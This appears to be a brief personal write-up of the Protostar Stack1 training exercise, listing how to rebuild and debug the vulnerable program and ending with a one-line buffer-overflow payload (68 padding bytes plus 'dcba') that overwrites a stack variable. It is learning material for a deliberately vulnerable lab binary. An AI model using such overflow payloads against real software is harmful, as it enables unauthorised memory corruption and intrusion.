# [Protostar Stack1](https://exploit.education/protostar/stack-one/)

## Steps
- Create stack1.c file contains the same data as https://exploit.education/protostar/stack-one/
- Add following line to ensure gcc can combine it
  ```
  #include <err.h>
  ```
- Run following commands to debug and understand the code
  ```
  - gcc -g -o stack1 stack1.c
  - gdb ./stack1
  - disassemble main
  ```
- ./stack1 $(python -c "print('A'*68 + 'dcba')")
